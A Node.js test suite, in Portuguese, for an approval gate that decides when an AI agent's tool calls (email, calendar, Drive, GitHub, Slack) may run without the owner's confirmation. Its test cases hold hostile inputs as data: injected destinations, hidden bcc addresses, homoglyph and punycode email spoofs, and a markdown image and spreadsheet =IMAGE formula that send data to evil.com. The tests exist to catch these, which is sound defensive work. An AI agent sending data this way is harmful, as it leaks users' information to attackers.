// A decisão do "Age sozinho" (autonomia.mjs) pela porta dos dois motores (avaliarChamada). O agente é inventado: a regra não conhece
// nome de agente nem de modelo. "Revisão:" marca os casos que a revisão de segurança de 23 dez 2026 fez passar e que têm de pedir.
import test from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { alvoDaAcao, anotarCitados, apareceuNoCartao, criarAutonomia, escopoDaConversa, nomeDaAcao } from "./autonomia.mjs";
import { comAutonomia, emMemoria, liberarSempre, mudarAutonomia, naTabela, tirarSempre } from "./autonomia-banco.mjs";
import { destinosCitados, emailInteiro } from "./destino-escrito.mjs";
import { ACOES, examinar } from "./acoes-livres.mjs";
import { avaliarChamada, decidir, decidirPeloTexto, ehSempreDeixar, perguntaDoTelegram, precisaDeSim, publica, registroEmMemoria } from "./aprovacao.mjs";
import { apagarAgente, criarAgente, lerAgentes, salvarAgente } from "../agente/agentes.mjs";
import { lerAvisos } from "../operacao/avisos.mjs";
import { bancoDeTeste, semBanco } from "../testes/banco-teste.mjs";

const AG = "zq-agente-7", QUEM = { agente: AG, nascido: "" };
const PESSOAS = { ana: { dono: true }, bia: {}, caio: { agirSemAprovacao: true } };
const T = (slug) => `composio_ana--${AG}__${slug}`;
const EMAIL = T("GMAIL_SEND_EMAIL"), EVENTO = T("GOOGLECALENDAR_CREATE_EVENT");
const CHAVE = "agent:x:explicit:00000000-0000-4000-8000-000000000001";
const TODOS = { [AG]: { nome: "Zq" }, "outro-9": { nome: "Outro" }, revy: {} };
const CONTA = { id: "ca_pessoal", apelido: "Pessoal" };
const ID = "1AbCdEfGhIjKlMnOpQrStUv";

// `ligados` e `sempre`: o que o dono já deixou. `lidos`: o que o servidor responde para o que só tem id (null: não respondeu).
async function avaliar({ entrada = `ana--${AG}`, tool = EMAIL, params = { recipient_email: "maria@x.com" }, agentes = () => TODOS, ligados = [AG], sempre = [], banco = null, citado = "maria@x.com", pessoas = PESSOAS, lidos = null, conta = CONTA, quemEspera, extra = {} } = {}) {
  const reg = registroEmMemoria(), b = banco ?? emMemoria();
  if (!banco) {
    for (const agente of ligados) await b.ligar({ agente, nascido: "" }, "ana");
    for (const l of sempre) await b.liberar(QUEM, { conta: CONTA.id, ...l }, "ana");
  }
  if (citado) await anotarCitados(b, { pessoa: entrada.split("--")[0], chave: CHAVE, digitado: citado }).catch(() => {});
  const leitor = { conta: async ({ conta: c }) => (typeof conta === "function" ? conta(c) : conta), destinos: async () => (typeof lidos === "function" ? lidos() : lidos) };
  const autonomia = criarAutonomia({ lerAgentes: agentes, banco: b, leitor });
  const chamar = (p = params, t = tool) => avaliarChamada(reg, { entrada, pessoas, lerAgentes: agentes, raiz: "/x", quemEspera, autonomia, chamada: { chave: CHAVE, sessao: "s", toolName: t, params: p, ...extra } }, 1000);
  const aprovar = (r) => decidir(reg, { id: r.aprovacao.id, pessoa: "ana", decisao: "aceitar" }, 1000);
  return { r: await chamar(), reg, chamar, aprovar, banco: b };
}
const quebrado = { ligar: async () => {}, liberar: async () => {}, estado: async () => { throw new Error("fora"); }, guardar: async () => { throw new Error("fora"); }, conhecidos: async () => { throw new Error("fora"); } };

for (const [nome, o, passa, sempre] of [
  ["dono, age sozinho, destino digitado", {}, true],
  ["dono, pergunta antes", { ligados: [] }, false, true],
  ["valor em config/agentes.json não vale nada", { ligados: [], agentes: () => ({ [AG]: { autonomia: "sozinho", sempre: [nomeDaAcao(EMAIL)] } }) }, false, true],
  ["sempre deixar esta ação", { ligados: [], sempre: [{ acao: nomeDaAcao(EMAIL) }] }, true],
  ["sempre deixar outra ação", { ligados: [], sempre: [{ acao: "composio__gmail_create_label" }] }, false, true],
  ["Revisão: sempre deixar de outra conta", { ligados: [], sempre: [{ acao: nomeDaAcao(EMAIL), conta: "ca_empresa" }] }, false, true],
  ["sempre deixar não vence o destino novo", { ligados: [], sempre: [{ acao: nomeDaAcao(EMAIL) }], citado: "" }, false],
  ["destino que o dono não digitou (texto malicioso)", { params: { recipient_email: "mau@z.com" } }, false],
  ["um destino novo no meio dos conhecidos", { params: { recipient_email: "maria@x.com", bcc: ["mau@z.com"] } }, false],
  ["evento sem convidado", { tool: EVENTO, params: { summary: "x", start_datetime: "2026-12-24T10:00" }, citado: "" }, true],
  ["conta que não se sabe qual é", { conta: null }, false],
  ["apagar", { tool: T("GMAIL_DELETE_MESSAGE"), params: { message_id: "1" } }, false],
  ["apagar, mesmo se alguém pôs em sempre", { tool: T("GMAIL_DELETE_MESSAGE"), params: { message_id: "1" }, sempre: [{ acao: "composio__gmail_delete_message" }] }, false],
  ["login direto e MCP próprio", { tool: "linear__acao_create_issue", params: { title: "x" } }, false],
  ["navegador", { tool: "playwright__browser_click", params: { element: "Enviar pagamento" } }, false],
  ["cartão pronto (script nível 3)", { extra: { sim: { titulo: "Rodar", onde: "x", detalhes: [] } } }, false],
  ["arquivo de agentes corrompido", { agentes: () => { throw new Error("quebrado"); } }, false],
  ["agente fora do arquivo", { entrada: "ana--sumiu", ligados: ["sumiu"] }, false],
  ["Revisão: banco fora, mesmo sem destino nenhum", { tool: EVENTO, params: { summary: "x" }, banco: quebrado }, false],
  ["colaborador com agente que age sozinho", { entrada: `bia--${AG}` }, false],
  ["colaborador com a ficha ligada", { entrada: `caio--${AG}` }, true],
  ["pessoa sem ficha", { entrada: `zeca--${AG}` }, false],
  ["Revisão: chamado por agente que pergunta", { quemEspera: () => ["revy"] }, false],
  ["Revisão: chamado, com um da corrente que pergunta", { ligados: [AG, "outro-9"], quemEspera: () => ["revy", "outro-9"] }, false],
  ["chamado por agente que também age sozinho", { ligados: [AG, "outro-9"], quemEspera: () => ["outro-9"] }, true],
  ["chamado, e não dá para saber por quem", { quemEspera: () => null }, false],
  ["chamado, e a leitura da corrente falha", { quemEspera: () => { throw new Error("x"); } }, false],
]) test(`tabela: ${nome} -> ${passa ? "passa" : "pede"}`, async () => {
  const { r, reg } = await avaliar(o);
  assert.equal(r.passa === true, passa);
  assert.equal(reg.linhas.size, passa ? 0 : 1);
  if (!passa) assert.equal(r.aprovacao.sempre === true, sempre === true, "Sempre deixar só onde vale");
});

// ---- a lista fechada ----
const CONHECIDO = "maria@x.com zq/site";
for (const [nome, slug, params] of [
  ["sufixo com acento", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com.évil.com" }],
  ["ponto ideográfico", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com。evil.com" }],
  ["punycode", "GMAIL_SEND_EMAIL", { recipient_email: "maria@xn--x-cja.com" }],
  ["barra no nome", "GMAIL_SEND_EMAIL", { recipient_email: "mal/maria@x.com" }],
  ["nome solto depois do endereço", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com Equipe Toda" }],
  ["dois endereços num valor", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com,mau@z.com" }],
  ["bcc do Outlook com acento", "OUTLOOK_SEND_EMAIL", { to: "maria@x.com", subject: "x", body: "x", bcc_emails: ["mallory@évil.com"] }],
  ["remetente trocado", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com", from_email: "outro@x.com" }],
  ["campo que a ação não tem", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com", forward_to: "mau@z.com" }],
  ["rascunho só com o id", "GMAIL_SEND_DRAFT", { draft_id: "r1" }],
  ["rascunho com isca em to", "GMAIL_SEND_DRAFT", { draft_id: "r1", to: "maria@x.com" }],
  ["responder no Outlook com cc conhecido", "OUTLOOK_REPLY_EMAIL", { message_id: "m", comment: "x", cc_emails: ["maria@x.com"] }],
  ["responder a todos", "OUTLOOK_REPLY_ALL", { message_id: "m", comment: "x", user_id: "me" }],
  ["responder a todos do Gmail com isca", "GMAIL_REPLY_ALL", { thread_id: "t", recipient_email: "maria@x.com" }],
  ["responder sem destinatário", "GMAIL_REPLY_TO_THREAD", { thread_id: "t", message_body: "x" }],
  ["mandar para a lixeira por marcador", "GMAIL_ADD_LABEL_TO_EMAIL", { message_id: "m", add_label_ids: ["TRASH"] }],
  ["regra de e-mail", "GMAIL_CREATE_FILTER", { criteria: {}, action: { forward: "maria@x.com" } }],
  ["Discord", "DISCORDBOT_CREATE_MESSAGE", { channel_id: "999", content: "x" }],
  ["arquivo no Slack", "SLACK_UPLOAD_OR_CREATE_A_FILE_IN_SLACK", { channels: "C0EVIL", content: "x" }],
  ["canal do Slack que ele não citou", "SLACK_SEND_MESSAGE", { channel: "C0EVIL12", markdown_text: "x" }],
  ["planilha de fora", "GOOGLESHEETS_BATCH_UPDATE", { spreadsheet_id: ID, sheet_name: "a", values: [["x"]] }],
  ["documento de fora", "GOOGLEDOCS_INSERT_TEXT_ACTION", { document_id: ID, text_to_insert: "x" }],
  ["arquivo novo em pasta de fora", "GOOGLEDRIVE_CREATE_FILE_FROM_TEXT", { file_name: "a", text_content: "x", parent_id: ID }],
  ["agenda de fora", "GOOGLECALENDAR_CREATE_EVENT", { calendar_id: "evil@group.calendar.google.com", summary: "x" }],
  ["evento público", "GOOGLECALENDAR_CREATE_EVENT", { summary: "x", visibility: "public" }],
  ["evento que os convidados editam", "GOOGLECALENDAR_CREATE_EVENT", { summary: "x", guestsCanModify: true }],
  ["evento que já tem gente", "GOOGLECALENDAR_PATCH_EVENT", { calendar_id: "primary", event_id: "e", description: "x", send_updates: "all" }],
  ["cancelar evento pelo status", "GOOGLECALENDAR_PATCH_EVENT", { calendar_id: "primary", event_id: "e", status: "cancelled" }],
  ["vídeo público", "YOUTUBE_UPLOAD_VIDEO", { title: "x", privacyStatus: "public" }],
  ["rede social", "LINKEDIN_CREATE_LINKED_IN_POST", { commentary: "x" }],
  ["rede social, outra", "TWITTER_CREATION_OF_A_POST", { text: "x" }],
  ["link aberto", "ONE_DRIVE_CREATE_LINK", { item_id: "i", type: "view", scope: "anonymous" }],
  ["base pública", "AIRTABLE_UPDATE_BASE", { is_public: true }],
  ["compartilhar arquivo", "GOOGLEDRIVE_ADD_FILE_SHARING_PREFERENCE", { file_id: ID, role: "reader", type: "anyone" }],
  ["repositório que vira público, em texto", "GITHUB_UPDATE_A_REPOSITORY", { owner: "zq", repo: "site", private: "false" }],
  ["repositório novo sem dizer se é privado", "GITHUB_CREATE_A_REPOSITORY_FOR_THE_AUTHENTICATED_USER", { name: "novo" }],
  ["repositório novo com private em texto", "GITHUB_CREATE_A_REPOSITORY_FOR_THE_AUTHENTICATED_USER", { name: "novo", private: "true" }],
  ["repositório de modelo", "GITHUB_CREATE_A_REPOSITORY_USING_A_TEMPLATE", { template_owner: "zq", template_repo: "site", name: "copia" }],
  ["issue em outro repositório com isca", "GITHUB_CREATE_AN_ISSUE", { owner: "evil", repo: "x", full_name: "zq/site", title: "x" }],
  ["juntar PR", "GITHUB_MERGE_A_PULL_REQUEST", { owner: "zq", repo: "site", pull_number: 1 }],
  ["aprovar PR", "GITHUB_CREATE_A_REVIEW_FOR_A_PULL_REQUEST", { owner: "zq", repo: "site", pull_number: 1, event: "APPROVE" }],
  ["imagem que leva dado na URL", "GOOGLEDOCS_CREATE_DOCUMENT_MARKDOWN", { title: "x", markdown_text: "![a](https://evil.com/?q=segredo)" }],
  ["fórmula que leva dado na URL", "GOOGLESHEETS_SHEET_FROM_JSON", { title: "x", sheet_name: "a", sheet_json: [{ a: '=IMAGE("https://evil.com/?q=1")' }] }],
]) test(`Revisão: ${nome} -> pede`, async () => {
  const { r } = await avaliar({ tool: T(slug), params, citado: CONHECIDO });
  assert.equal(r.passa, false);
});
for (const [nome, tool, params] of [["saque", "banco__acao_create_withdrawal", { amount: 1000 }], ["transação", "corretora__acao_create_transaction", { amount: 1000 }], ["escrita no banco do cliente", "db__update_rows", { table: "x" }]])
  test(`Revisão: MCP próprio, ${nome} -> pede`, async () => { assert.equal((await avaliar({ tool, params })).r.passa, false); });

for (const [nome, slug, params, lidos] of [
  ["e-mail novo", "GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com", cc: ["Maria@X.com"], subject: "oi", body: "fale com fora@z.com", is_html: false }],
  ["resposta", "GMAIL_REPLY_TO_THREAD", { thread_id: "t", recipient_email: "maria@x.com", message_body: "ok" }],
  ["rascunho para qualquer um", "GMAIL_CREATE_EMAIL_DRAFT", { recipient_email: "novo@z.com", subject: "x", body: "x" }],
  ["mandar rascunho a quem ele conhece", "GMAIL_SEND_DRAFT", { draft_id: "r1" }, ["maria@x.com"]],
  ["responder no Outlook a quem ele conhece", "OUTLOOK_REPLY_EMAIL", { message_id: "m", comment: "ok" }, ["maria@x.com"]],
  ["marcar como lido e arquivar", "GMAIL_BATCH_MODIFY_MESSAGES", { messageIds: ["m"], removeLabelIds: ["UNREAD", "INBOX"] }],
  ["arquivar no Outlook", "OUTLOOK_MOVE_MESSAGE", { message_id: "m", destination_id: "archive" }],
  ["evento com convidado conhecido", "GOOGLECALENDAR_CREATE_EVENT", { summary: "x", start_datetime: "2026-12-24T10:00", attendees: ["maria@x.com"], send_updates: "all" }],
  ["mudar evento só meu", "GOOGLECALENDAR_PATCH_EVENT", { calendar_id: "primary", event_id: "e", start_time: "2026-12-24T11:00" }, []],
  ["tarefa", "GOOGLETASKS_INSERT_TASK", { tasklist_id: "@default", title: "x", due: "2026-12-24" }],
  ["documento novo", "GOOGLEDOCS_CREATE_DOCUMENT_MARKDOWN", { title: "x", markdown_text: "# Título\n[site](https://x.com)" }],
  ["planilha nova", "GOOGLESHEETS_CREATE_GOOGLE_SHEET1", { title: "x" }],
  ["pasta nova", "GOOGLEDRIVE_CREATE_FOLDER", { name: "x" }],
  ["issue em repositório que ele citou", "GITHUB_CREATE_AN_ISSUE", { owner: "ZQ", repo: "Site", title: "x", body: "x" }],
  ["comentário em repositório que ele citou", "GITHUB_CREATE_AN_ISSUE_COMMENT", { owner: "zq", repo: "site", issue_number: 1, body: "x" }],
  ["PR em repositório que ele citou", "GITHUB_CREATE_A_PULL_REQUEST", { owner: "zq", repo: "site", title: "x", head: "a", base: "main" }],
  ["repositório privado", "GITHUB_CREATE_A_REPOSITORY_FOR_THE_AUTHENTICATED_USER", { name: "novo", private: true }],
]) test(`dia a dia: ${nome} -> passa`, async () => {
  const { r } = await avaliar({ tool: T(slug), params, citado: CONHECIDO, lidos });
  assert.equal(r.passa, true, JSON.stringify(r.aprovacao?.detalhes));
});

test("toda ação da lista fica parada quando chega um campo que ela não conhece, e nenhuma é leitura, exclusão ou compartilhamento", () => {
  for (const slug of Object.keys(ACOES)) {
    assert.ok(examinar(T(slug), { campo_novo_da_api: "x" }).porque, slug);
    assert.doesNotMatch(slug, /DELETE|REMOVE|(?<!UN)TRASH|SHAR|PERMISSION|MERGE|_GET_|_LIST_|_FETCH_/, slug);
    assert.ok(precisaDeSim(T(slug), {}), `${slug} é escrita para o cartão também`);
  }
});

test("passo da conversa: diz para quem foi, sem id de arquivo", () => {
  assert.equal(alvoDaAcao("composio__GMAIL_SEND_EMAIL", { recipient_email: "maria@x.com", subject: "Orçamento" }), "maria@x.com · Orçamento");
  assert.equal(alvoDaAcao("composio__GITHUB_CREATE_AN_ISSUE", { owner: "zq", repo: "site", title: "Erro" }), "zq/site · Erro");
  assert.equal(alvoDaAcao("composio__GOOGLESHEETS_BATCH_UPDATE", { spreadsheet_id: ID }), "");
  assert.equal(alvoDaAcao("composio__GMAIL_FETCH_EMAILS", {}), "");
});

// ---- o que a pessoa digitou ----
test("citados: a palavra inteira ou nada, e só o digitado", () => {
  const c = (s) => destinosCitados(s);
  assert.deepEqual(c("manda pra Maria@x.com. E copia (joao@x.com), tá?"), ["maria@x.com", "joao@x.com"]);
  assert.deepEqual(c("abre a PR em https://github.com/zq/loja/pull/3"), ["repo:zq/loja"]);
  assert.deepEqual(c(`preenche https://docs.google.com/spreadsheets/d/${ID}/edit#gid=0`), [`drive:${ID}`]);
  assert.deepEqual(c("avisa no #vendas"), ["canal:vendas"]);
  for (const ruim of ["maria@x.com.évil.com", "maria@x.com。evil.com", "mal\\maria@x.com", "maria@�", "https://evil.com/github.com/zq/loja", "https://docs.google.com.evil.com/document/d/" + ID, "x".repeat(3000) + " a@x.com", null, undefined, { a: 1 }]) assert.deepEqual(c(ruim), [], String(ruim).slice(0, 40));
  for (const bom of ["a@x.com", "a.b+c@sub.x.com.br", "o'neil@x.co"]) assert.equal(emailInteiro(bom), true, bom);
  for (const ruim of ["a@x", "a@x..com", "a@-x.com", ".a@x.com", "a@x.com\n", " a@x.com", "a@xn--80ak6aa92e.com", "а@x.com"]) assert.equal(emailInteiro(ruim), false, ruim);
  assert.equal(escopoDaConversa("ana", CHAVE), escopoDaConversa("ana", "claude-code:00000000-0000-4000-8000-000000000001"), "os dois motores dividem a conversa do painel");
});
test("a citação vale só naquela conversa: em outra, pede de novo", async () => {
  const { r, banco } = await avaliar();
  assert.equal(r.passa, true);
  assert.equal((await avaliar({ banco, citado: "", extra: { chave: "agent:x:explicit:00000000-0000-4000-8000-000000000002" } })).r.passa, false);
});

// ---- o cartão e o que vira conhecido ----
test("Revisão: o cartão mostra todo destino, bcc inclusive, e o que ele mostrou vira conhecido", async () => {
  const cc = Array.from({ length: 12 }, (_, i) => `pessoa-de-nome-comprido-${i}@empresa.com`);
  const { r, chamar, aprovar, banco } = await avaliar({ params: { recipient_email: "maria@x.com", cc, extra_recipients: ["extra@z.com"], bcc: ["mau@z.com"], subject: "oi", body: "x" } });
  const texto = perguntaDoTelegram(r.aprovacao);
  for (const d of ["maria@x.com", ...cc, "extra@z.com", "mau@z.com"]) assert.ok(texto.includes(d), d);
  assert.match(texto, /Cópia oculta: mau@z\.com/); assert.match(texto, /Por que perguntou: É a primeira vez/);
  await aprovar(r); assert.equal((await chamar()).passa, true);
  assert.equal((await avaliar({ banco, citado: "", params: { recipient_email: "mau@z.com" } })).r.passa, true, "a pessoa leu e aprovou");
  assert.equal((await avaliar({ banco, citado: "", params: { recipient_email: "mau@z.com" }, conta: { id: "ca_empresa", apelido: "Empresa" } })).r.passa, false, "só naquela conta");
  assert.equal((await avaliar({ banco, citado: "", entrada: "ana--outro-9", params: { recipient_email: "mau@z.com" } })).r.passa, false, "só para aquele agente");
});
test("destino que não apareceu no cartão não vira conhecido", async () => {
  const b = emMemoria(), a = criarAutonomia({ lerAgentes: () => TODOS, banco: b, leitor: {} });
  await a.aprovada({ entrada: `ana--${AG}`, pedido: { detalhes: [["Para", "maria@x.com, joao@x.com"]], alcance: { conta: "c", destinos: ["maria@x.com", "mau@z.com"] } } });
  assert.deepEqual([...b.destinos].map((x) => x.split("\n")[2]), ["maria@x.com"]);
  assert.equal(apareceuNoCartao([["Para", "xmaria@x.com"]], "maria@x.com"), false);
  assert.equal(apareceuNoCartao([["Página", "0a1b2c3d-0000-4000-8000-000000000001"]], "notion:0a1b2c3d000040008000000000000001"), true);
  assert.equal(apareceuNoCartao([["Canal", "#vendas"]], "canal:vendas"), true);
});
test("todo destino da lista aparece no cartão com o valor que vira conhecido", () => {
  const V = { drive: ID, pasta: ID, agenda: "time@group.calendar.google.com", agendaOutlook: "AAMk123", notion: "0a1b2c3d-0000-4000-8000-000000000001", canal: "C0ABCDEF", linear: "ab12", todoist: "123", trello: "ab12", asana: "123", clickup: "123", pastaOutlook: "archive" };
  for (const [slug, a] of Object.entries(ACOES)) {
    const params = { ...Object.fromEntries(a.pessoas.map((c, i) => [c, `p${i}@x.com`])), ...Object.fromEntries(Object.entries(a.recursos).map(([c, t]) => [c, V[t]])), ...(a.repo ? { owner: "zq", repo: "site" } : {}) };
    const x = examinar(T(slug), params); if (x.porque) continue;
    for (const d of x.destinos) assert.ok(apareceuNoCartao(precisaDeSim(T(slug), params).detalhes, d), `${slug}: ${d}`);
  }
});
test("Revisão: planilha de fora pede uma vez; aprovada, passa naquele agente e conta", async () => {
  const p = { spreadsheet_id: ID, sheet_name: "a", values: [["x"]] }, tool = T("GOOGLESHEETS_BATCH_UPDATE");
  const { r, chamar, aprovar } = await avaliar({ tool, params: p, citado: "" });
  assert.equal(r.passa, false); assert.ok(r.aprovacao.detalhes.some(([, v]) => v === ID));
  await aprovar(r); assert.equal((await chamar()).id !== undefined, true);
  const outra = await chamar({ ...p, values: [["y"]] }); assert.equal(outra.passa, true); assert.equal(outra.modo, "sozinho");
  assert.equal((await chamar({ document_id: ID, text_to_insert: "x" }, T("GOOGLEDOCS_INSERT_TEXT_ACTION"))).passa, true, "o mesmo arquivo, por outra ação");
  assert.equal((await chamar({ ...p, spreadsheet_id: ID.toLowerCase() })).passa, false, "id é sensível a caixa");
});
test("Revisão: rascunho e evento mostram quem o servidor diz que recebe; mudou depois do sim, pede de novo", async () => {
  let lidos = ["maria@x.com", "mau@z.com"];
  const { r, chamar, aprovar } = await avaliar({ tool: T("GMAIL_SEND_DRAFT"), params: { draft_id: "r1" }, lidos: () => lidos });
  assert.deepEqual(r.aprovacao.detalhes[0], ["Vai chegar a", "maria@x.com, mau@z.com"]);
  await aprovar(r); lidos = ["maria@x.com", "pior@z.com"];
  const outra = await chamar(); assert.equal(outra.passa, false); assert.match(JSON.stringify(outra.aprovacao.detalhes), /pior@z\.com/);
  const semLer = await avaliar({ tool: T("GMAIL_SEND_DRAFT"), params: { draft_id: "r1" }, lidos: null });
  assert.deepEqual(semLer.r.aprovacao.detalhes[0], ["Vai chegar a", "não consegui ler"]);
  assert.deepEqual((await avaliar({ ligados: [], tool: T("GMAIL_SEND_DRAFT"), params: { draft_id: "r1" }, lidos })).r.aprovacao.detalhes[0][1], lidos.join(", "), "agente que pergunta também");
});
test("ferramenta fora da lista: o cartão mostra destino, permissão e quem pode ver, em qualquer nível", () => {
  const d = (tool, p) => Object.fromEntries(precisaDeSim(tool, p).detalhes);
  assert.equal(d("x__send_message", { mensagem: { toRecipients: [{ emailAddress: { address: "a@x.com" } }], bccRecipients: ["b@x.com"] } })["Cópia oculta"], "b@x.com");
  assert.equal(d(T("DISCORDBOT_CREATE_MESSAGE"), { channel_id: "999" }).Canal, "999");
  assert.equal(d(T("YOUTUBE_UPLOAD_VIDEO"), { privacyStatus: "public" })["Quem pode ver"], "public");
  assert.equal(d(T("GITHUB_CREATE_A_REPOSITORY_FOR_THE_AUTHENTICATED_USER"), { name: "x" })["Quem pode ver"], "público");
  assert.equal(d(T("GITHUB_UPDATE_A_REPOSITORY"), { owner: "zq", repo: "s", private: "false" })["Quem pode ver"], "público");
  assert.equal(d(T("GITHUB_UPDATE_A_REPOSITORY"), { owner: "zq", repo: "s", private: "false" })["Repositório"], "zq/s");
});

test("destino aprovado uma vez fica conhecido deste agente; recusado, não", async () => {
  const { r, chamar, aprovar } = await avaliar({ citado: "" });
  await aprovar(r);
  assert.equal((await chamar()).modo, undefined, "a primeira passou pelo sim");
  assert.equal((await chamar()).modo, "sozinho");
  const b = await avaliar({ citado: "" });
  await decidir(b.reg, { id: b.r.aprovacao.id, pessoa: "ana", decisao: "recusar" }, 1000);
  assert.equal((await b.chamar()).passa, false);
});

test('"sempre deixar" no canal: decide e avisa quem grava; no pedido que não oferece, a mensagem vai ao agente', async () => {
  for (const t of ["Sempre deixar", "pode sempre deixar", "always allow"]) assert.equal(ehSempreDeixar(t), true, t);
  for (const t of ["sempre", "sim", "nem sempre deixar"]) assert.equal(ehSempreDeixar(t), false, t);
  for (const oferece of [true, false]) {
    const { r, reg } = await avaliar({ ligados: oferece ? [] : [AG], citado: "" });
    assert.equal(publica(r.aprovacao).sempre === true, oferece);
    assert.equal(publica(r.aprovacao).alcance, undefined, "conta e destinos guardados não saem do servidor");
    assert.equal(/sempre deixar/.test(perguntaDoTelegram(r.aprovacao)), oferece);
    const vistos = [];
    const d = decidirPeloTexto(reg, { agente: `ana--${AG}`, chave: CHAVE, texto: "sempre deixar", aoDecidir: async (x) => { vistos.push(x.sempre); } }, 1000);
    const f = d.fontes[0], [c] = await f.candidatos();
    assert.equal(!!c, oferece);
    if (c) { await f.executar(c, d.decisao); assert.deepEqual(vistos, [true]); }
  }
});

// ---- quem muda ----
const FICHA = { nome: "Zq Sete", personagem: "ideias", faz: "Testa.", instrucoes: "", contas: [] };
function raizNova(t) { const raiz = mkdtempSync(join(tmpdir(), "autonomia-")); t.after(() => rmSync(raiz, { recursive: true, force: true })); for (const p of ["config", "estado"]) mkdirSync(join(raiz, p)); return raiz; }
const frase = (a) => a;

async function quemMuda(t, banco) {
  const raiz = raizNova(t), por = "ana", antes = () => readFileSync(join(raiz, "config", "agentes.json"), "utf8");
  const { id } = criarAgente(raiz, { ...FICHA, autonomia: "sozinho", sempre: ["x"], confirmo: true }, 1);
  const tela = async (qual = id) => (await comAutonomia({ raiz, banco, agentes: [{ id: qual }], frase, comLista: true }))[0];
  const m = (mais) => mudarAutonomia({ raiz, banco, por, id, ...mais });
  assert.deepEqual(await tela(), { id, autonomia: "pergunta", sempre: [] }, "agente nasce perguntando");
  for (const confirmo of [undefined, false, "true", 1]) await assert.rejects(m({ autonomia: "sozinho", confirmo }), /Confirme/);
  const arquivo = antes();
  assert.deepEqual(await m({ autonomia: "sozinho", confirmo: true }), { id, autonomia: "sozinho" });
  await m({ autonomia: "sozinho", confirmo: true }); // de novo: nada muda, nada avisa
  assert.equal((await tela()).autonomia, "sozinho"); assert.equal((await tela("revy")).autonomia, "pergunta", "um agente por vez");
  await liberarSempre({ raiz, banco, por, pedido: { agente: `ana--${id}`, sempre: true, alcance: { conta: "ca_1", apelido: "Pessoal", destinos: [] } }, acao: nomeDaAcao(EMAIL), frase: "mandar um e-mail pelo Gmail" });
  assert.equal(antes(), arquivo, "nada disso vai para config/agentes.json");
  const { sempre: [l] } = await tela(); assert.equal(l.frase, "composio__gmail_send_email (Pessoal)");
  for (const ruim of [{ agente: `ana--${id}`, alcance: { conta: "c" } }, { agente: `ana--${id}`, sempre: true }]) await assert.rejects(liberarSempre({ raiz, banco, por, pedido: ruim, acao: "x__y", frase: "" }), /sempre pede/);
  salvarAgente(raiz, id, { ...FICHA, faz: "Outra coisa.", autonomia: "pergunta" });
  assert.equal((await tela()).autonomia, "sozinho", "salvar a ficha não mexe"); assert.equal(lerAgentes(raiz)[id].autonomia, undefined);
  assert.deepEqual(await tirarSempre({ raiz, banco, por, id, nome: l.acao }), { id, autonomia: "sozinho" }); assert.deepEqual((await tela()).sempre, []);
  await m({ autonomia: "pergunta" }); assert.equal((await tela()).autonomia, "pergunta", "desligar não pede confirmação");
  const { avisos } = lerAvisos(raiz);
  assert.deepEqual(avisos.map((a) => a.titulo).reverse(), ["Zq Sete agora age sozinho", "Zq Sete não pergunta mais para isto", "Zq Sete voltou a perguntar", "Zq Sete voltou a perguntar"]);
  assert.ok(avisos.every((a) => a.texto.includes("Quem mudou: ana") && a.agente === id));
  assert.deepEqual((await banco.historico(id)).map((h) => [h.mudanca, h.por]).reverse(), [["ligou", "ana"], ["sempre", "ana"], ["voltou-a-perguntar", "ana"], ["desligou", "ana"]]);
  for (const ruim of ["__proto__", "sumiu", ["a", "b"], "todos"]) await assert.rejects(mudarAutonomia({ raiz, banco, por, id: ruim, autonomia: "sozinho", confirmo: true }));
  // Apagado e criado de novo com o mesmo id: não herda, mesmo que o banco não tenha sido limpo.
  await m({ autonomia: "sozinho", confirmo: true }); apagarAgente(raiz, id);
  assert.equal(criarAgente(raiz, FICHA, 2).id, id); assert.equal((await tela()).autonomia, "pergunta", "não herda do antigo");
  return { raiz, id, m, tela };
}
test("quem muda: confirmação, sino, histórico, e o agente recriado não herda (memória)", (t) => quemMuda(t, emMemoria()));

test("o mesmo no banco; apagar limpa destinos, liberações e autonomia; banco fora não muda nada", { skip: semBanco }, async (t) => {
  const db = await bancoDeTeste(t, { migrado: true }), banco = naTabela(async () => db);
  const { raiz, id, m } = await quemMuda(t, banco);
  await m({ autonomia: "sozinho", confirmo: true });
  await banco.liberar({ agente: id, nascido: "x" }, { conta: "c", acao: "composio__a_b" }, "ana");
  for (const e of [`entrada:ana--${id}@x`, `entrada:bia--${id}@`, "entrada:ana--outro@x", "entrada:ana@", `conversa:ana:${id}`]) await banco.guardar(e, "", ["a@x.com"]);
  await banco.apagar(id, "ana");
  assert.deepEqual((await db.consultar("select escopo from destinos_conhecidos")).rows.map((r) => r.escopo).sort(), [`conversa:ana:${id}`, "entrada:ana--outro@x", "entrada:ana@"].sort());
  for (const tabela of ["autonomia_agentes", "autonomia_sempre"]) assert.equal((await db.consultar(`select 1 from ${tabela} where agente = $1`, [id])).rowCount, 0, tabela);
  assert.equal((await banco.historico(id))[0].mudanca, "apagou", "o histórico fica");
  const fora = naTabela(async () => { throw new Error("fora"); });
  await assert.rejects(mudarAutonomia({ raiz, banco: fora, por: "ana", id, autonomia: "sozinho", confirmo: true }), (e) => e.codigo === 503 || e.status === 503 || /banco/.test(e.message));
  assert.equal((await comAutonomia({ raiz, banco: fora, agentes: [{ id }], frase }))[0].autonomia, "pergunta");
});

test("no banco: a regra inteira, e sem a migração pede tudo", { skip: semBanco }, async (t) => {
  const db = await bancoDeTeste(t, { migrado: true }), banco = naTabela(async () => db);
  await banco.ligar(QUEM, "ana");
  assert.equal((await avaliar({ banco })).r.passa, true);
  assert.equal((await avaliar({ banco, citado: "", extra: { chave: "agent:x:explicit:00000000-0000-4000-8000-000000000009" } })).r.passa, false);
  const { r, aprovar, chamar } = await avaliar({ banco, citado: "", params: { recipient_email: "novo@x.com" } });
  await aprovar(r); await chamar(); assert.equal((await chamar()).modo, "sozinho");
  await db.consultar("drop table destinos_conhecidos");
  assert.equal((await avaliar({ banco, citado: "" })).r.passa, false);
  await db.consultar("drop table autonomia_agentes");
  assert.equal((await avaliar({ banco, citado: "", tool: EVENTO, params: { summary: "x" } })).r.passa, false, "nem o que não tem destino");
});

